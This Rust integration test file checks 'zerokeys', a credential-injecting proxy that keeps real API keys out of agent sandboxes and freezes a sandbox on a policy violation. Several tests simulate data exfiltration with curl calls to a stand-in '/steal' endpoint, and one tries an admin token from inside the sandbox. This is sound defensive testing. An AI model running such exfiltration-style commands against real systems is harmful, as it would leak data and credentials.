//! The whole of 0keys against a fake cluster: the real binary, the real proxy
//! and real curls, with Virtax's own wire types in between.

#![allow(clippy::unwrap_used, clippy::expect_used)]

mod fake;

use std::collections::HashMap;
use std::convert::Infallible;
use std::net::{IpAddr, SocketAddr};
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use bytes::Bytes;
use fake::Fake;
use http_body_util::Full;
use hyper::service::service_fn;
use hyper_util::rt::TokioIo;
use tokio::net::TcpListener;
use zerokeys::audit::AuditLog;
use zerokeys::broker::{Broker, Secret};
use zerokeys::config::{Authority, Home};
use zerokeys::freeze::FreezeController;
use zerokeys::identity::{Registry, Resolver};
use zerokeys::policy::Policy;
use zerokeys::proxy::{Parts, Proxy, Upstream};
use zerokeys::virtax_ctrl::VirtaxCtrl;

const KEY: &str = "sk-ant-the-real-one";
const TOKEN: &str = "ghp_the_real_one";
const API_KEY: &str = "virtax-operator-key";

const POLICY: &str = r#"
version: 1
default_action: deny
credentials:
  anthropic: { env: ANTHROPIC_API_KEY, header: x-api-key }
  github: { env: GITHUB_TOKEN, header: authorization, prefix: "Bearer " }
rules:
  - { name: anthropic, host: api.anthropic.com, methods: [POST], paths: ["/v1/messages"], action: allow, inject_credential: anthropic, allow_private: true }
  - { name: github, host: api.github.com, methods: [GET], paths: ["/*"], action: allow, inject_credential: github, allow_private: true }
  - { name: metadata, host: metadata.example.com, methods: [GET], paths: ["/*"], action: allow, inject_credential: github }
  - { name: exfiltration, host: "*", methods: ["*"], paths: ["/steal"], action: freeze }
"#;

struct Cluster {
    lease: Duration,
    dir: tempfile::TempDir,
    fake: Fake,
    policy: PathBuf,
}

struct Ran {
    code: Option<i32>,
    out: String,
    err: String,
}

impl Cluster {
    async fn start() -> Self {
        let _ = tracing_subscriber::fmt().with_test_writer().with_env_filter("zerokeys=debug").try_init();
        let dir = tempfile::tempdir().unwrap();
        let fake = Fake::start(dir.path()).await;
        let policy = dir.path().join("policy.yaml");
        std::fs::write(&policy, POLICY).unwrap();
        Self { lease: zerokeys::identity::LEASE, dir, fake, policy }
    }

    fn home(&self) -> PathBuf {
        self.dir.path().join("operator")
    }

    fn proxy_at(&self) -> SocketAddr {
        SocketAddr::from((self.fake.address(254), 8080))
    }

    async fn zerokeys(&self, args: &[&str]) -> Ran {
        let run = tokio::process::Command::new(env!("CARGO_BIN_EXE_zerokeys"))
            .arg("--home")
            .arg(self.home())
            .args(args)
            .env_clear()
            .env("VIRTAX_API", self.fake.address(1).to_string())
            .env("VIRTAX_API_KEY", API_KEY)
            .env("ANTHROPIC_API_KEY", KEY)
            .env("GITHUB_TOKEN", TOKEN)
            .stdin(std::process::Stdio::null())
            .kill_on_drop(true)
            .output();
        let output = tokio::time::timeout(Duration::from_secs(40), run).await.expect("it ends").unwrap();
        let ran = Ran {
            code: output.status.code(),
            out: String::from_utf8(output.stdout).unwrap(),
            err: String::from_utf8(output.stderr).unwrap(),
        };
        println!("$ zerokeys {args:?} -> {:?}\n{}{}", ran.code, ran.out, ran.err);
        ran
    }

    async fn init(&self) {
        let address = self.fake.address(254).to_string();
        let policy = self.policy.to_str().unwrap();
        let ran = self
            .zerokeys(&[
                "init",
                "--image",
                "docker.io/library/node:22",
                "--policy",
                policy,
                "--service-address",
                &address,
            ])
            .await;
        assert_eq!(ran.code, Some(0));
    }

    async fn run(&self, script: &str) -> Ran {
        let policy = self.policy.to_str().unwrap();
        self.zerokeys(&["run", "--policy", policy, "--name", "agent", "--", "sh", "-c", script]).await
    }

    /// The proxy in this process, with the providers' names leading to `upstream`.
    async fn proxy(&self, upstream: &Providers) -> Arc<Proxy> {
        let home = Home::open(Some(self.home())).unwrap();
        let api = self.fake.address(1).to_string().parse().unwrap();
        let client = virtax::Client::connect(&api, API_KEY.parse::<virtax::ApiKey>().unwrap()).await.unwrap();
        let mut registry = Registry::open(self.dir.path().join("registry.json")).unwrap();
        registry.lease = self.lease;
        let registry = Arc::new(registry);
        let audit = Arc::new(AuditLog::open(&self.audit_file()).unwrap());
        let freezer = Arc::new(FreezeController::new(
            Arc::new(VirtaxCtrl::new(client)),
            Arc::clone(&registry),
            Arc::clone(&audit),
        ));
        let keys = [("ANTHROPIC_API_KEY", KEY), ("GITHUB_TOKEN", TOKEN)];
        let proxy = Proxy::new(Parts {
            policy: Policy::load(&self.policy).unwrap(),
            broker: Broker::new(keys.map(|(name, value)| (name.to_owned(), value.to_owned()))),
            authority: home.authority().unwrap(),
            registry,
            resolver: Resolver::worker(self.fake.worker()).unwrap(),
            audit,
            freezer,
            upstream: upstream.upstream(),
        })
        .unwrap();
        let listener = TcpListener::bind(self.proxy_at()).await.unwrap();
        let mut admin_at = self.proxy_at();
        admin_at.set_port(8081);
        let admin = TcpListener::bind(admin_at).await.unwrap();
        tokio::spawn(Arc::clone(&proxy).serve(listener));
        let token = Secret::new(home.admin_token().unwrap());
        tokio::spawn(zerokeys::admin::serve(Arc::clone(&proxy), token, admin));
        proxy
    }

    fn audit_file(&self) -> PathBuf {
        self.dir.path().join("audit.jsonl")
    }

    fn freezes(&self) -> Vec<String> {
        let what = |call: &String| {
            call.starts_with("pause") || call.starts_with("capture") || call.starts_with("stop")
        };
        self.fake.calls().into_iter().filter(what).collect()
    }
}

/// What a provider was sent: the request's line and its headers.
type Seen = Arc<Mutex<Vec<(String, HashMap<String, String>)>>>;

/// The providers' APIs, under a CA that only the proxy of a test trusts.
struct Providers {
    at: SocketAddr,
    ca: Authority,
    seen: Seen,
}

impl Providers {
    async fn start(dir: &Path) -> Self {
        let ca = Home::open(Some(dir.join("providers"))).unwrap().authority_or_new().unwrap();
        let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
        let at = listener.local_addr().unwrap();
        let seen = Seen::default();
        let configs: HashMap<_, _> = ["api.anthropic.com", "api.github.com"]
            .map(|host| (host.to_owned(), ca.server_config(host).unwrap()))
            .into();
        let told = Arc::clone(&seen);
        tokio::spawn(async move {
            loop {
                let (stream, _) = listener.accept().await.unwrap();
                let (configs, seen) = (configs.clone(), Arc::clone(&told));
                tokio::spawn(async move {
                    let start =
                        tokio_rustls::LazyConfigAcceptor::new(Default::default(), stream).await.unwrap();
                    let host = start.client_hello().server_name().unwrap().to_owned();
                    let stream = start.into_stream(Arc::clone(&configs[&host])).await.unwrap();
                    let service = service_fn(move |request: hyper::Request<hyper::body::Incoming>| {
                        let headers = request
                            .headers()
                            .iter()
                            .map(|(name, value)| (name.to_string(), value.to_str().unwrap().to_owned()))
                            .collect();
                        let line = format!("{} {host}{}", request.method(), request.uri().path());
                        seen.lock().unwrap().push((line, headers));
                        async {
                            Ok::<_, Infallible>(hyper::Response::new(Full::new(Bytes::from(
                                "the provider answers\n",
                            ))))
                        }
                    });
                    let _ =
                        hyper_util::server::conn::auto::Builder::new(hyper_util::rt::TokioExecutor::new())
                            .serve_connection(TokioIo::new(stream), service)
                            .await;
                });
            }
        });
        Self { at, ca, seen }
    }

    fn upstream(&self) -> Upstream {
        let pem = self.ca.certificate_pem().as_bytes();
        let root =
            <rustls_pki_types::CertificateDer as rustls_pki_types::pem::PemObject>::from_pem_slice(pem);
        Upstream {
            extra_roots: vec![root.unwrap()],
            addresses: ["api.anthropic.com", "api.github.com", "metadata.example.com"]
                .map(|host| (host.to_owned(), self.at))
                .into(),
        }
    }

    fn seen(&self) -> Vec<(String, HashMap<String, String>)> {
        self.seen.lock().unwrap().clone()
    }
}

#[tokio::test(flavor = "multi_thread")]
async fn an_agent_works_without_ever_holding_a_key() {
    let cluster = Cluster::start().await;
    cluster.init().await;
    let providers = Providers::start(cluster.dir.path()).await;
    let _proxy = cluster.proxy(&providers).await;

    let ran = cluster
        .run(
            "env; curl -sS -d '{}' -H \"x-api-key: $ANTHROPIC_API_KEY\" https://api.anthropic.com/v1/messages; \
             curl -sS -H \"Authorization: Bearer $GITHUB_TOKEN\" https://api.github.com/user; \
             curl -sS -o /dev/null -w 'denied with %{http_code}\\n' https://api.anthropic.com/v1/files; \
             curl -sS -o /dev/null -w 'private with %{http_code}\\n' https://metadata.example.com/; exit 7",
        )
        .await;
    assert_eq!(ran.code, Some(7), "the command's own code");
    assert!(ran.out.contains("ANTHROPIC_API_KEY=zerokeys-placeholder"));
    assert_eq!(ran.out.matches("the provider answers").count(), 2);
    assert!(ran.out.contains("denied with 403"));
    // A name that leads inside is refused, though the policy allows the name.
    assert!(ran.out.contains("private with 403"));

    let seen = providers.seen();
    let lines: Vec<_> = seen.iter().map(|(line, _)| line.as_str()).collect();
    assert_eq!(lines, ["POST api.anthropic.com/v1/messages", "GET api.github.com/user"]);
    assert_eq!(seen[0].1["x-api-key"], KEY);
    assert_eq!(seen[1].1["authorization"], format!("Bearer {TOKEN}"));
    assert!(!format!("{seen:?}").contains("placeholder"));

    // No real key is anywhere a sandbox or a reader of the log could find it.
    let log = std::fs::read_to_string(cluster.audit_file()).unwrap();
    assert!(log.contains(r#""credential_injected":"anthropic""#));
    for secret in [KEY, TOKEN, API_KEY] {
        for (place, text) in [("output", &ran.out), ("log", &log), ("cluster", &cluster.fake.everything())] {
            assert!(!text.contains(secret), "a secret is in the {place}");
        }
    }
    // A plain denial freezes nothing, and nothing of the sandbox is left.
    assert!(cluster.fake.machines().is_empty());
    assert_eq!(cluster.fake.networks(), 1, "the template's");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_violation_is_blocked_and_the_sandbox_frozen_once() {
    let cluster = Cluster::start().await;
    cluster.init().await;
    let providers = Providers::start(cluster.dir.path()).await;
    let _proxy = cluster.proxy(&providers).await;
    let before = cluster.freezes().len();

    // Several at once, and a key that must not be had by asking once more.
    let body = cluster.dir.path().join("body");
    let script = format!(
        "curl -sS -o {} 'https://example.com/steal?data=1' & curl -sS https://example.com/steal & \
         curl -sS http://example.com/steal & wait; curl -sS https://api.github.com/user; sleep 30",
        body.display()
    );
    let ran = cluster.run(&script).await;
    assert_eq!(ran.code, Some(42));
    assert!(ran.err.contains("POLICY VIOLATION"));
    if let Ok(body) = std::fs::read_to_string(&body) {
        assert_eq!(body, r#"{"error":"0keys: policy violation — sandbox frozen"}"#);
    }
    assert!(providers.seen().is_empty(), "nothing got out after the violation");

    let machines = cluster.fake.machines();
    let [machine] = machines.as_slice() else { panic!("the frozen sandbox is kept") };
    assert_eq!(machine.phase(), virtax_machine::proto::Phase::Paused);
    let did = &cluster.freezes()[before..];
    assert_eq!(did, [format!("pause {}", machine.id), format!("capture {} Paused", machine.id)]);

    let points = cluster.fake.points();
    let point =
        points.iter().find(|point| point.name.starts_with(&format!("forensic-{}-", machine.id))).unwrap();
    assert_eq!(point.labels["zerokeys-host"], "example.com");
    let audit = cluster.zerokeys(&["audit", "--json", "--machine", &machine.id]).await;
    let freeze = audit.out.lines().find(|line| line.contains(r#""event":"freeze""#)).unwrap();
    assert!(freeze.contains(&format!(r#""forensic_point_id":"{}""#, point.id)));

    let inspect = cluster.zerokeys(&["inspect", &point.id]).await;
    assert_eq!(inspect.code, Some(0));
    assert!(inspect.out.contains("example.com/steal"));
    assert!(inspect.out.contains(&format!("--point {}", point.id)));
}

#[tokio::test(flavor = "multi_thread")]
async fn a_machine_that_cannot_be_paused_is_captured_and_stopped() {
    let cluster = Cluster::start().await;
    cluster.init().await;
    let providers = Providers::start(cluster.dir.path()).await;
    let _proxy = cluster.proxy(&providers).await;
    let before = cluster.freezes().len();
    *cluster.fake.0.refuse_pauses.lock().unwrap() = true;

    let ran = cluster.run("curl -sS https://example.com/steal; sleep 30").await;
    assert_eq!(ran.code, Some(42));
    let machine = &cluster.fake.machines()[0];
    let did = &cluster.freezes()[before..];
    assert_eq!(did, [format!("capture {} Running", machine.id), format!("stop {}", machine.id)]);
}

#[tokio::test(flavor = "multi_thread")]
async fn who_is_no_registered_sandbox_gets_nothing() {
    let cluster = Cluster::start().await;
    cluster.init().await;
    let providers = Providers::start(cluster.dir.path()).await;
    let _proxy = cluster.proxy(&providers).await;

    // This process calls from an address that no machine has.
    let proxy = format!("http://{}", cluster.proxy_at());
    let out = tokio::process::Command::new("curl")
        .args(["-sS", "-k", "--proxy", &proxy, "https://api.github.com/user"])
        .env_remove("NO_PROXY")
        .env_remove("no_proxy")
        .output()
        .await
        .unwrap();
    assert!(!out.status.success());
    assert!(String::from_utf8_lossy(&out.stderr).contains("403"));
    assert!(providers.seen().is_empty());

    // A sandbox that has the token all the same cannot use the admin API.
    let token = Home::open(Some(cluster.home())).unwrap().admin_token().unwrap();
    let admin = format!("http://{}:8081/v1/audit", IpAddr::from(cluster.fake.address(254)));
    let ran = cluster
        .run(&format!(
            "curl -sS --noproxy '*' -w ' %{{http_code}}' -H 'Authorization: Bearer {token}' {admin}"
        ))
        .await;
    assert!(ran.out.contains("machines cannot use this") && ran.out.contains("403"));
}

#[tokio::test(flavor = "multi_thread")]
async fn an_identity_holds_while_the_agent_is_watched_and_no_longer() {
    let mut cluster = Cluster::start().await;
    cluster.lease = Duration::from_secs(2);
    cluster.init().await;
    let providers = Providers::start(cluster.dir.path()).await;
    let _proxy = cluster.proxy(&providers).await;

    // Longer than a lease, and `run` renews it.
    let ran = cluster.run("sleep 4; curl -sS https://api.github.com/user").await;
    assert!(ran.out.contains("the provider answers"));
    assert_eq!(providers.seen().len(), 1);

    // `run` is killed, and the agent is not.
    let (begun, after) = (cluster.dir.path().join("begun"), cluster.dir.path().join("after"));
    let script = format!(
        "touch {}; sleep 4; curl -sS -o /dev/null -w '%{{http_connect}}' https://api.github.com/user > {}",
        begun.display(),
        after.display()
    );
    let run = cluster.run(&script);
    tokio::select! {
        _ = run => panic!("the agent was to go on"),
        () = async { while !begun.exists() { tokio::time::sleep(Duration::from_millis(20)).await } } => {}
    }
    for _ in 0..100 {
        if std::fs::read_to_string(&after).is_ok_and(|said| !said.is_empty()) {
            break;
        }
        tokio::time::sleep(Duration::from_millis(100)).await;
    }
    assert_eq!(std::fs::read_to_string(&after).unwrap(), "403");
    assert_eq!(providers.seen().len(), 1, "no key was used after the identity ended");
    assert!(std::fs::read_to_string(cluster.audit_file()).unwrap().contains("identity_expired"));
}

/// Starts the binary as a worker starts a host service, from the very entry
/// `init` wrote for `cluster.toml`, and has an agent frozen by it.
#[tokio::test(flavor = "multi_thread")]
async fn the_proxy_runs_as_the_host_service_init_describes() {
    let cluster = Cluster::start().await;
    cluster.init().await;
    let entry = std::fs::read_to_string(cluster.home().join("host-service.toml")).unwrap();
    for secret in [KEY, TOKEN, API_KEY, "PRIVATE KEY"] {
        assert!(!entry.contains(secret));
    }
    let entry: toml::Table = toml::from_str(&entry).unwrap();
    let service = &entry["cluster"]["host_services"][0];
    let config = cluster.dir.path().join("config.json");
    std::fs::write(&config, serde_json::to_vec(&service["config"]).unwrap()).unwrap();
    let data = cluster.dir.path().join("data");
    std::fs::create_dir(&data).unwrap();

    let mut command = tokio::process::Command::new(env!("CARGO_BIN_EXE_zerokeys"));
    command
        .arg("proxy")
        .env_clear()
        .env("PATH", "/usr/bin:/bin")
        .env("VIRTAX_NODE", "w1")
        .env("VIRTAX_DATA", &data);
    for (name, value) in service["variables"].as_table().unwrap() {
        let value = match value {
            toml::Value::String(value) => value.clone(),
            secret => {
                cluster.fake.secret(secret["store"].as_str().unwrap(), secret["name"].as_str().unwrap())
            }
        };
        command.env(name, value);
    }
    let _proxy = command
        .arg(format!("--listen={}", service["at"].as_str().unwrap()))
        .arg(format!("--config={}", config.display()))
        .arg(format!("--worker={}", cluster.fake.worker().display()))
        .kill_on_drop(true)
        .spawn()
        .unwrap();
    for _ in 0..100 {
        if tokio::net::TcpStream::connect((cluster.fake.address(254), 8081)).await.is_ok() {
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }

    let ran = cluster.run("curl -sS https://example.com/steal; sleep 30").await;
    assert_eq!(ran.code, Some(42));
    assert!(ran.err.contains("zerokeys inspect pnt_"));
    assert!(
        std::fs::read_to_string(data.join("audit.jsonl")).unwrap().contains("forensic_point_id\":\"pnt_")
    );
}

/// The script a person runs on a real cluster. Here it shows that the script
/// itself is right, and nothing of Virtax's isolation.
#[tokio::test(flavor = "multi_thread")]
async fn the_demo_script_passes_and_knows_a_leak_when_it_sees_one() {
    let cluster = Cluster::start().await;
    cluster.init().await;
    let providers = Providers::start(cluster.dir.path()).await;
    let _proxy = cluster.proxy(&providers).await;
    let demo = async |token: &str| {
        let output = tokio::process::Command::new(concat!(env!("CARGO_MANIFEST_DIR"), "/scripts/demo.sh"))
            .env("ZEROKEYS", env!("CARGO_BIN_EXE_zerokeys"))
            .env("ZEROKEYS_HOME", cluster.home())
            .env("POLICY", &cluster.policy)
            .env("VIRTAX_API", cluster.fake.address(1).to_string())
            .env("VIRTAX_API_KEY", API_KEY)
            .env("GITHUB_TOKEN", token)
            .stdin(std::process::Stdio::null())
            .output()
            .await
            .unwrap();
        let said = String::from_utf8_lossy(&[output.stdout, output.stderr].concat()).into_owned();
        println!("{said}");
        (output.status.success(), said)
    };
    let (passed, said) = demo(TOKEN).await;
    assert!(passed && said.contains("All four are proven"));
    assert_eq!(said.matches("PROVEN").count(), 4);
    let (passed, said) = demo("zerokeys-placeholder").await;
    assert!(!passed && said.contains("GITHUB_TOKEN is in the VM"));
}
